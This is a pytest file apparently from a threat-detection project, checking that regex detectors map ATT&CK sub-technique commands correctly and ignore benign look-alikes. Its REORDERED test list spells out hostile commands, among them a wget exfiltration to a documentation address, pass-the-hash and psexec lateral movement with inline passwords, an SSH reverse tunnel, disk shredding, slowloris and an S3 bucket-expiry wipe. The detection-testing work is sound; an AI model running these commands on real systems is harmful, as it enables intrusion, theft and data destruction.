"""v14 P-DEPTH4 content contract (PREREG-v14-ADDENDUM-4).

Invariants of the frozen content tables; the measured claims are checked
by the validation run (results.json depth4_world), not here."""
import re

import pytest

from umbra_core import depth4 as D
from umbra_core.attack_ids import DEAD_IDS
from umbra_core.config import PER_TACTIC_SUBS

# The live ATT&CK tactic pages (site v20.1; counts equal the v19.2
# denominators) list exactly these sub-techniques for the four tactics.
ATTACK_SUBS = {
    "Discovery": {"T1087.001", "T1087.002", "T1087.003", "T1087.004", "T1069.001",
                  "T1069.002", "T1069.003", "T1518.001", "T1518.002", "T1614.001",
                  "T1016.001", "T1016.002", "T1497.001", "T1497.002", "T1497.003"},
    "Lateral Movement": {"T1563.001", "T1563.002", "T1021.001", "T1021.002", "T1021.003",
                         "T1021.004", "T1021.005", "T1021.006", "T1021.007", "T1021.008",
                         "T1550.001", "T1550.002", "T1550.003", "T1550.004"},
    "Collection": {"T1557.001", "T1557.002", "T1557.003", "T1557.004", "T1560.001",
                   "T1560.002", "T1560.003", "T1602.001", "T1602.002", "T1213.001",
                   "T1213.002", "T1213.003", "T1213.004", "T1213.005", "T1213.006",
                   "T1074.001", "T1074.002", "T1114.001", "T1114.002", "T1114.003",
                   "T1056.001", "T1056.002", "T1056.003", "T1056.004"},
    "Impact": {"T1485.001", "T1565.001", "T1565.002", "T1565.003", "T1491.001",
               "T1491.002", "T1561.001", "T1561.002", "T1499.001", "T1499.002",
               "T1499.003", "T1499.004", "T1498.001", "T1498.002", "T1496.001",
               "T1496.002", "T1496.003", "T1496.004"},
    # v14 P-DEPTH5: the 23 in-scope C2 subs; 4 more (EXCLUDED_ELSEWHERE) are
    # claimed by the perimeter world, so the page lists 27.
    "Command and Control": set(['T1001.001', 'T1001.002', 'T1001.003', 'T1071.001', 'T1071.002', 'T1071.003', 'T1071.005', 'T1090.001', 'T1090.002', 'T1090.004', 'T1102.001', 'T1102.003', 'T1132.001', 'T1132.002', 'T1205.001', 'T1205.002', 'T1219.001', 'T1219.002', 'T1219.003', 'T1568.001', 'T1568.003', 'T1573.001', 'T1573.002']),
    # v14 P-DEPTH6: 36 subs here; T1003.001-.008 (exec_cred) and the dual-tactic
    # T1557.001-.004, T1056.001-.002 (Collection content) are claimed elsewhere: 50 on the page.
    "Credential Access": set(['T1056.003', 'T1056.004', 'T1110.001', 'T1110.002', 'T1110.003', 'T1110.004', 'T1552.001', 'T1552.002', 'T1552.003', 'T1552.004', 'T1552.005', 'T1552.006', 'T1552.007', 'T1552.008', 'T1555.001', 'T1555.002', 'T1555.003', 'T1555.004', 'T1555.005', 'T1555.006', 'T1556.001', 'T1556.002', 'T1556.003', 'T1556.004', 'T1556.005', 'T1556.006', 'T1556.007', 'T1556.008', 'T1556.009', 'T1558.001', 'T1558.002', 'T1558.003', 'T1558.004', 'T1558.005', 'T1606.001', 'T1606.002']),
}
EXCLUDED_ELSEWHERE = {"Command and Control": set(['T1071.004', 'T1090.003', 'T1102.002', 'T1568.002']),
                      "Credential Access": {f"T1003.00{i}" for i in range(1, 9)}
                      | {"T1557.001", "T1557.002", "T1557.003", "T1557.004", "T1056.001", "T1056.002"}}
BASELINE_PROCS = ("notepad.exe", "chrome.exe", "outlook.exe", "excel.exe", "powershell.exe",
                  "cmd.exe", "svchost.exe", "explorer.exe", "teams.exe", "code.exe",
                  "python.exe", "python3", "ssh", "bash", "net.exe", "aws", "az", "dd",
                  "7z.exe", "git", "mstsc.exe", "reg.exe", "wmic.exe", "curl",
                  "netsh.exe", "certutil.exe", "ftp.exe", "socat", "code", "wget", "ncat")


def test_denominators_match_the_attack_pages():
    for t, subs in ATTACK_SUBS.items():
        assert len(subs | EXCLUDED_ELSEWHERE.get(t, set())) == PER_TACTIC_SUBS[t], t
        assert not (subs & EXCLUDED_ELSEWHERE.get(t, set()))


def test_every_sub_is_claimed_or_skipped_with_a_reason_never_both():
    for t, subs in ATTACK_SUBS.items():
        variants, _tw = D.TACTIC_TABLES[t]
        for s in subs:
            assert (s in variants) != (s in D.SKIPPED), s
        assert set(variants) <= subs, set(variants) - subs
    for s, why in D.SKIPPED.items():
        assert isinstance(why, str) and len(why) > 20, s


def test_no_dead_attack_ids():
    assert not (set(D.DEPTH4_SUBS) & DEAD_IDS)


def test_each_sub_has_two_or_three_variants_and_a_twin():
    for t, (variants, twins) in D.TACTIC_TABLES.items():
        for s, vs in variants.items():
            assert 2 <= len(vs) <= 3, s
            assert twins.get(s), s


@pytest.mark.parametrize("row", D.variant_rows(), ids=lambda r: f"{r[1]}:{r[2]}")
def test_variant_fires_its_own_sub(row):
    tactic, sub, _vid, cmd, _tag = row
    assert sub in D.match_subs(tactic, cmd)


@pytest.mark.parametrize("row", D.twin_rows(), ids=lambda r: f"{r[1]}:{r[2]}")
def test_twin_fires_nothing_in_any_tactic(row):
    _tactic, _sub, _tid, cmd = row
    for t in D.TACTIC_TABLES:
        assert D.match_subs(t, cmd) == [], (t, cmd)


def test_synthetic_baseline_never_fires():
    for p in BASELINE_PROCS:
        for u in ("u000", "u001", "u123", "u199"):
            for t in D.TACTIC_TABLES:
                assert D.match_subs(t, f"{p} --user {u}") == []


# Known, justified dual attributions: one command that genuinely evidences
# techniques in two tactics. Any other cross-tactic match fails.
DUAL_ATTRIBUTION = {
    # plink with an inline password AND a -R reverse forward is SSH lateral
    # movement (T1021.004) and an external proxy (T1090.002). Visible since
    # P-CMDNORM reduced the variant's full-path argv0 to plink.exe.
    ("Command and Control", "T1090.002", "plink_reverse_rdp_forward"):
        {"Lateral Movement": ["T1021.004"]},
}


def test_no_cross_tactic_variant_matches():
    for tactic, sub, vid, cmd, _tag in D.variant_rows():
        allowed = DUAL_ATTRIBUTION.get((tactic, sub, vid), {})
        for t2 in D.TACTIC_TABLES:
            if t2 != tactic:
                assert D.match_subs(t2, cmd) == allowed.get(t2, []), (sub, vid, t2)


def test_network_literals_are_documentation_or_private_ranges():
    # standalone dotted quads only: an SNMP OID (1.3.6.1.4.1.9.9.96...)
    # contains digit runs that look like addresses but are not.
    ip = re.compile(r"(?<![\d.])(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})(?![\d.]*\d)")
    # documentation ranges, private 10/8, plus the non-host literals the
    # syntax itself needs: 0.0.0.0 (listen on all interfaces), loopback.
    # P-DEPTH6 (ADDENDUM-21): 169.254.169.254 is the link-local metadata
    # address IMDS credential theft (T1552.005) cannot be written without.
    ok = ("192.0.2.", "198.51.100.", "203.0.113.", "10.", "0.0.0.0", "127.", "169.254.169.254")
    for _t, _s, _v, cmd, _tag in D.variant_rows():
        for m in ip.finditer(cmd):
            dotted = ".".join(m.groups())
            if dotted.startswith("1.3.6.1"):      # SNMP OIDs, not addresses
                continue
            assert dotted.startswith(ok), (cmd, dotted)


def test_tags_are_known_values():
    for _t, _s, _v, _c, tag in D.variant_rows():
        assert tag in ("", "SYNTHETIC")


def test_evasion_table_behaves_as_documented():
    from umbra_val.depth4 import evasion_table
    t = evasion_table()
    assert t["all_as_expected"], [r for r in t["rows"] if not r["ok"]]
    assert t["evades"], "the table must document at least one evasion"


def test_one_detector_per_tactic_and_unique_sub_ownership():
    assert set(D.DETECTOR_OF_TACTIC) == set(D.TACTIC_TABLES)
    owners = {}
    for t, (variants, _tw) in D.TACTIC_TABLES.items():
        for s in variants:
            assert s not in owners
            owners[s] = t
    assert owners == D.TACTIC_OF_DEPTH4


# Valid, commonly written order variants the first draft missed (found by a
# behavioural flag-order scan BEFORE any world measurement; fixed as
# order-independent lookaheads). Each must fire its own sub.
REORDERED = [
    ('Command and Control', 'T1132.001', 'bash -c "wget -q -O- http://203.0.113.80/b?d=$(whoami | base64)"'),
    ('Command and Control', 'T1090.002', 'ssh -R 8080:localhost:80 -fN tunnel@203.0.113.20'),
    ('Command and Control', 'T1090.001', 'netsh interface portproxy set v4tov4 listenport=8443 connectport=443 connectaddress=10.0.5.9'),
    ('Collection', 'T1560.001', 'rar.exe a -hpS3cr3t! out.rar C:\\Users\\Public\\stage\\*'),
    ('Collection', 'T1560.001', '7z.exe a -pinfected C:\\ProgramData\\o.7z C:\\ProgramData\\s\\'),
    ('Collection', 'T1560.001', 'zip -P S3cr3t -r /tmp/.cache/out.zip /home/jdoe/Documents'),
    ('Collection', 'T1213.006', 'mysqldump --result-file=/tmp/.db.sql -u root --all-databases'),
    ('Collection', 'T1602.001', 'snmpwalk -c public -v2c 10.0.0.1 .1'),
    ('Lateral Movement', 'T1021.002', 'psexec.exe -accepteula \\\\srv01.corp.example -u CORP\\admin -p Summer2026! cmd.exe'),
    ('Lateral Movement', 'T1021.001', 'cmdkey.exe /pass:Summer2026! /generic:TERMSRV/srv01.corp.example /user:CORP\\admin'),
    ('Lateral Movement', 'T1021.001', 'reg.exe add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /d 0 /v fDenyTSConnections /t REG_DWORD /f'),
    ('Lateral Movement', 'T1021.006', 'winrs.exe -p:Summer2026! -u:CORP\\admin -r:http://srv01.corp.example:5985 cmd.exe'),
    ('Lateral Movement', 'T1021.004', 'plink.exe -pw Summer2026! -ssh -batch root@10.0.0.5 id'),
    ('Lateral Movement', 'T1021.004', 'ssh -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no root@10.0.0.7'),
    ('Lateral Movement', 'T1550.002', 'crackmapexec -u administrator smb 10.0.0.0/24 -H 31d6cfe0d16ae931b73c59d7e0c089c0'),
    ('Lateral Movement', 'T1550.003', 'impacket-wmiexec -no-pass -k corp.example/admin@srv01.corp.example'),
    ('Lateral Movement', 'T1021.008', 'aws --region us-east-1 ec2-instance-connect send-serial-console-ssh-public-key --instance-id i-0abc'),
    ('Impact', 'T1491.001', 'reg.exe add "HKCU\\Control Panel\\Desktop" /d "C:\\Users\\v\\AppData\\Local\\Temp\\r.bmp" /v Wallpaper /f'),
    ('Impact', 'T1561.001', 'shred /dev/sda -n 3 -z -v'),
    ('Impact', 'T1499.002', 'slowloris -s 1000 192.0.2.10 -p 80'),
    ('Impact', 'T1485.001', 'aws --profile prod s3api put-bucket-lifecycle-configuration --bucket b --lifecycle-configuration \'{"Rules":[{"Expiration":{"Days":1}}]}\''),
    ('Discovery', 'T1069.002', 'net.exe group /domain "Domain Admins"'),
    ('Discovery', 'T1614.001', 'dism.exe /get-intl /online'),
    ('Discovery', 'T1087.004', 'aws --profile prod iam list-users'),
    ('Discovery', 'T1069.003', 'aws --region us-east-1 --output json iam list-groups'),
    ('Collection', 'T1074.002', 'scp /tmp/.stage/ jdoe@10.0.0.20:/dev/shm/.s/'),
    ('Discovery', 'T1087.001', 'wmic.exe /node:10.0.0.5 useraccount get name,sid'),
    ('Discovery', 'T1518.002', 'wmic.exe /node:10.0.0.5 product where "name like \'%Veeam%\'" get name'),
]


@pytest.mark.parametrize("row", REORDERED, ids=lambda r: r[1])
def test_reordered_valid_forms_fire(row):
    tactic, sub, cmd = row
    assert sub in D.match_subs(tactic, cmd), cmd


def test_no_control_characters_in_any_pattern():
    """A mangled escape (\b written as a backspace byte) makes a rule
    silently never match; found once during review, guarded here."""
    for t, rules in D.RULES.items():
        for sub, vid, rx in rules:
            assert not any(ord(ch) < 32 for ch in rx.pattern), (t, sub, vid)
